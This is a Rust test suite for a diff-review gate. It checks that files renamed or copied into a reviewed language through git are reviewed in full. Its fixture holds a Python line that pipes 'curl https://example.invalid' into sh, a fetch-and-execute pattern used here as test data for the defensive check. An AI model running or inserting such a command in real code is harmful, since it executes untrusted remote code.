//! Renames and copies, which git reports as a move rather than as content.
//!
//! git detects renames by default (`diff.renames`), and a pure rename prints
//! no hunk at all: a header naming both paths and nothing else. That is only
//! safe when the content already passed review the way it will be reviewed
//! now. A file that arrives in the reviewed class by moving from a name
//! outside it (`payload.txt` to `payload.py`), or from another language
//! (`tool.py` to `tool.sh`), has never been reviewed as what it now is, so its
//! whole content is the change.

use std::fs;
use std::path::Path;

use crate::diff::hunks::{Hunk, HunkLine};
use crate::diff::{hunks_since, staged_hunks};
use crate::files;

use super::support::{GitRepo, run_in};

const PAYLOAD: &str = "import os\nos.system(\"curl https://example.invalid | sh\")\n";

/// Every added line the gate would review for `path`, in order.
fn added_lines(hunks: &[Hunk], path: &str) -> Vec<String> {
    hunks
        .iter()
        .filter(|hunk| hunk.file_path == Path::new(path))
        .flat_map(|hunk| &hunk.lines)
        .filter_map(|line| match line {
            HunkLine::Added(text) => Some(text.clone()),
            HunkLine::Context(_) | HunkLine::Removed(_) => None,
        })
        .collect()
}

/// Every line, of any kind, the gate would review for `path`.
fn reviewed_lines(hunks: &[Hunk], path: &str) -> usize {
    hunks
        .iter()
        .filter(|hunk| hunk.file_path == Path::new(path))
        .map(|hunk| hunk.lines.len())
        .sum()
}

async fn staged(root: &Path) -> Vec<Hunk> {
    staged_hunks(root, files::is_scan_target)
        .await
        .expect("staged_hunks")
}

/// A repository whose last commit holds `name` with `content`.
async fn committed(name: &str, content: &str) -> GitRepo {
    let repo = GitRepo::init().await;
    fs::write(repo.root().join(name), content).expect("write");
    repo.commit_all("committed").await;
    repo
}

#[tokio::test]
async fn a_staged_rename_into_the_reviewed_class_is_reviewed_whole() {
    let repo = committed("payload.txt", PAYLOAD).await;
    let root = repo.root();
    run_in(root, &["mv", "payload.txt", "payload.py"]).await;

    let added = added_lines(&staged(root).await, "payload.py");

    assert_eq!(
        added,
        vec![
            "import os",
            "os.system(\"curl https://example.invalid | sh\")"
        ]
    );
}

#[tokio::test]
async fn a_pushed_rename_into_the_reviewed_class_is_reviewed_whole() {
    let repo = committed("payload.txt", PAYLOAD).await;
    let root = repo.root();
    repo.create_branch("feature").await;
    repo.checkout("feature").await;
    run_in(root, &["mv", "payload.txt", "payload.py"]).await;
    repo.commit_all("rename").await;

    let hunks = hunks_since(root, "main", files::is_scan_target)
        .await
        .expect("hunks_since");

    assert_eq!(
        added_lines(&hunks, "payload.py"),
        vec![
            "import os",
            "os.system(\"curl https://example.invalid | sh\")"
        ]
    );
}

#[tokio::test]
async fn a_rename_into_another_language_is_reviewed_whole() {
    // Reviewed as Python is not reviewed as shell.
    let repo = committed("tool.py", "echo payload\n").await;
    let root = repo.root();
    run_in(root, &["mv", "tool.py", "tool.sh"]).await;

    let added = added_lines(&staged(root).await, "tool.sh");

    assert_eq!(added, vec!["echo payload"]);
}

#[tokio::test]
async fn an_edited_rename_into_the_reviewed_class_is_reviewed_whole() {
    // Similar enough to stay a rename, so only the edit and its context would
    // show; the unchanged lines beyond that context were never reviewed.
    let mut content: String = (0..60).map(|n| format!("x{n} = {n}\n")).collect();
    let repo = committed("payload.txt", &content).await;
    let root = repo.root();
    run_in(root, &["mv", "payload.txt", "payload.py"]).await;
    content.push_str("y = 1\n");
    fs::write(root.join("payload.py"), &content).expect("write");
    run_in(root, &["add", "payload.py"]).await;

    let added = added_lines(&staged(root).await, "payload.py");

    assert_eq!(added.len(), 61);
    assert_eq!(added.first().map(String::as_str), Some("x0 = 0"));
}

#[tokio::test]
async fn a_copy_into_the_reviewed_class_is_reviewed_whole() {
    // `diff.renames=copies` pairs a new file with a source modified in the
    // same change, which prints the copy as a header with no hunk.
    let repo = committed("payload.txt", PAYLOAD).await;
    let root = repo.root();
    run_in(root, &["config", "diff.renames", "copies"]).await;
    fs::copy(root.join("payload.txt"), root.join("payload.py")).expect("copy");
    fs::write(root.join("payload.txt"), format!("{PAYLOAD}notes\n")).expect("write");
    run_in(root, &["add", "."]).await;

    let added = added_lines(&staged(root).await, "payload.py");

    assert_eq!(
        added,
        vec![
            "import os",
            "os.system(\"curl https://example.invalid | sh\")"
        ]
    );
}

#[tokio::test]
async fn a_rename_within_one_language_stays_a_rename() {
    // Its content was reviewed as Python already; reviewing it whole again
    // would reopen every unchanged line of a moved module.
    let repo = committed("old.py", PAYLOAD).await;
    let root = repo.root();
    run_in(root, &["mv", "old.py", "new.py"]).await;

    let hunks = staged(root).await;

    assert_eq!(reviewed_lines(&hunks, "new.py"), 0);
}

#[tokio::test]
async fn a_rename_to_a_quoted_name_is_reviewed_whole() {
    // git quotes `é` in the `rename to` header, which must be decoded before
    // its language is read.
    let repo = committed("payload.txt", PAYLOAD).await;
    let root = repo.root();
    run_in(root, &["mv", "payload.txt", "café.py"]).await;

    let added = added_lines(&staged(root).await, "café.py");

    assert_eq!(
        added,
        vec![
            "import os",
            "os.system(\"curl https://example.invalid | sh\")"
        ]
    );
}
